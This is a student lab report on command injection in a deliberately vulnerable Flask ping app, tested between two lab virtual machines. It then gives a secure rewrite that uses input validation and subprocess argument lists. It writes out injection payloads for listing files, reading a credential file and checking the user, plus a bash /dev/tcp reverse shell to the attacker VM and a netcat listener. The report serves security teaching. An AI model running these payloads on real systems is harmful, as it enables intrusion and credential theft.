**LAB REPORT**

**Lab 03 — Command Injection &**

**Remote Code Execution (RCE)**

**Objective**

Demonstrate command injection vulnerabilities by exploiting an unvalidated Flask web app,  
escalating from file enumeration to a full reverse shell, then remediating with a secure version.

# **1. Introduction**

Command Injection is a web security vulnerability where user input is passed directly into a system command without any validation or sanitisation. This allows an attacker to inject extra commands alongside the intended one, tricking the server into executing them.

In this lab, a deliberately vulnerable Flask web application was deployed on an Ubuntu (victim) machine. A Kali Linux (attacker) machine was used to exploit the vulnerability through a series of escalating attacks, culminating in a full Reverse Shell / Remote Code Execution (RCE).

| Attacker Machine | Kali Linux — IP: 192.168.56.4 |
| :---- | :---- |
| **Victim Machine** | Ubuntu — IP: 192.168.56.6 |
| **Vulnerable App** | Flask Ping Tool running on port 5000 |
| **Vulnerability** | Command Injection via unsanitised os.popen() call |

# **2. Environment Setup**

## **2.1 Getting Ubuntu's IP Address**

The ip a command was run on the Ubuntu machine to identify its network address. The victim machine was found to be at 192.168.56.6 on the host-only adapter interface enp0s3.

![alt text](ss/1.png)

## **2.2 Installing Flask on Ubuntu**

The initial attempt to install Flask using sudo pip3 install flask failed with an "externally-managed-environment" error because Ubuntu 24 restricts system-wide pip installs to protect the OS Python environment.

![alt text](ss/2.png)

To resolve this, Flask was installed via the apt package manager using: sudo apt install python3-flask. This installs the Debian-packaged version of Flask and all its dependencies correctly.

![alt text](ss/3.png)

## **2.3 Creating the Vulnerable App (app.py)**

The vulnerable Flask application was created using the nano text editor. The app accepts an IP address as user input and passes it directly to os.popen() without any validation — this is the core vulnerability.

![alt text](ss/4.png)

| Code Line | What It Does |
| :---- | :---- |
| request.args.get("ip") | Takes whatever the user typed as input |
| "ping \-c 1 " \+ ip | Glues user input directly onto a system command — the vulnerability |
| os.popen() | Sends the command to the OS shell to execute |
| .read() | Captures output and sends it back to the browser |

## **2.4 Running the App**

The Flask development server was started with python3 app.py. The app began listening on all interfaces (0.0.0.0) on port 5000, making it accessible from the Kali machine.

![alt text](ss/5.png)

# **3. Command Injection Attacks**

## **3.1 Verifying Access — Normal Input**

From Kali's browser, the app was accessed at http://192.168.56.6:5000. A normal IP address (8.8.8.8) was submitted to confirm the app was functional and the ping command executed as intended.

![alt text](ss/6.png)

![alt text](ss/7.png)

## **3.2 Attack 1 — List Server Files**

**Payload:** 8.8.8.8; ls

The semicolon (;) operator was used to chain a second command after the ping. The ls command listed all files in the server's home directory, revealing app.py, secret.txt, and other files. This demonstrates that the attacker can now enumerate the server's filesystem.

![alt text](ss/8.png)

## **3.3 Attack 2 — Read a Sensitive File**

**Payload:** 8.8.8.8; cat secret.txt

The cat command was used to read the contents of secret.txt. The output revealed admin\_password=12345 — a sensitive credential stored on the server. This shows that command injection can lead to immediate data exfiltration.

![alt text](ss/9.png)

## **3.4 Attack 3 — Identify the Running User**

**Payload:** 8.8.8.8 && whoami

The && operator runs the second command only if the first succeeds. The whoami command returned tandin — confirming the app is running as the standard user account, which still has significant file system access.

![alt text](ss/10.png)

# **4. Reverse Shell — Remote Code Execution**

## **4.1 What is a Reverse Shell?**

A reverse shell is the most powerful outcome of command injection. Instead of reading output in a browser, the attacker obtains a live interactive terminal on the victim machine. The connection direction is flipped: the victim connects OUT to the attacker, bypassing inbound firewall rules.

| Connection Type | Direction | Firewall Result |
| :---- | :---- | :---- |
| Normal (Bind Shell) | Attacker → Victim | Blocked (inbound rules) |
| Reverse Shell | Victim → Attacker | Allowed (outbound traffic) |

## **4.2 Step 1 — Start the Listener on Kali**

Before injecting the payload, a Netcat listener was started on Kali on port 4444\. This keeps the port open and waiting for an incoming connection from the victim machine.

**Command:** nc \-lvnp 4444

![alt text](ss/11.png)

## **4.3 Step 2 — Get Kali's IP Address**

The ip a command was run on Kali to confirm its IP address as 192.168.56.4 — this is the address the victim machine must connect back to.

![alt text](ss/12.png)

## **4.4 Step 3 — Inject the Reverse Shell Payload**

The following reverse shell payload was injected into the Ping Tool form. The bash \-c wrapper forces the use of bash (required for the /dev/tcp trick). The victim's shell is redirected to connect back to Kali on port 4444\.

; bash \-c 'bash \-i \>& /dev/tcp/192.168.56.4/4444 0\>&1'

![alt text](ss/13.png)

## **4.5 Step 4 — Shell Received on Kali**

The Netcat listener on Kali received an incoming connection from the Ubuntu machine. The attacker now has a fully interactive shell on the victim, as confirmed by running whoami, hostname, and cat secret.txt directly from Kali.

![alt text](ss/14.png)

![alt text](ss/15.png)

This constitutes full Remote Code Execution (RCE). Every command typed on Kali executes on the Ubuntu machine — on a system the attacker does not own.

# **5. Remediation — Secure Version**

## **5.1 Secure App Code**

A hardened version of the app (secure\_app.py) was written using two key security fixes: input validation with a regex, and subprocess.run() with argument lists (no shell string concatenation).

![alt text](ss/16.png)

## **5.2 What Makes It Secure**

| Fix Applied | Why It Works |
| :---- | :---- |
| re.match(r'^\[0-9\\.\]+$', ip) | Rejects any input that is not a valid IP — semicolons, pipes, backticks all fail |
| subprocess.run(\["ping", "-c", "1", ip\]) | Arguments passed as a list — the shell never interprets them, so ; and && have no special meaning |
| timeout=5 | Prevents the server hanging if the command takes too long |

## **5.3 Proof — Injection Blocked**

When the same injection payloads were submitted to the secure app, the server responded with "Invalid IP\!" and refused to execute any command. The attack surface was completely eliminated.

![alt text](ss/17.png)

![alt text](ss/18.png)

# **6. Reverse Shell Workflow Summary**

| Step | Action | Where |
| :---- | :---- | :---- |
| 1 | nc \-lvnp 4444 — open listener | Kali |
| 2 | Inject bash reverse shell payload via browser form | Kali browser |
| 3 | Flask app passes payload to OS shell via os.popen() | Ubuntu |
| 4 | Ubuntu bash opens outbound connection to Kali:4444 | Ubuntu |
| 5 | Kali receives the connection — full shell on Ubuntu | Kali |

# **7. Conclusion**

This lab demonstrated how a single missing line of input validation can escalate from reading a web page all the way to full Remote Code Execution. Starting with a simple command injection using the ; operator, the attacks progressively escalated to reading sensitive credentials and finally gaining a live reverse shell on the victim machine — all through a web form that was intended only to ping an IP address.

The lab highlights that security is not just about firewalls and antivirus software. It starts at the code level, with developers validating and sanitising every piece of user input before it ever touches the operating system. The fix was straightforward: validate input with a regex and use subprocess.run() with argument lists instead of string concatenation.

| Attack | Payload Used | Outcome |
| :---- | :---- | :---- |
| File Enumeration | 8.8.8.8; ls | Full directory listing exposed |
| Credential Theft | 8.8.8.8; cat secret.txt | admin\_password=12345 stolen |
| User Identification | 8.8.8.8 && whoami | Running as user "tandin" |
| Reverse Shell (RCE) | ; bash \-c 'bash \-i \>& /dev/tcp/...' | Full interactive shell on victim |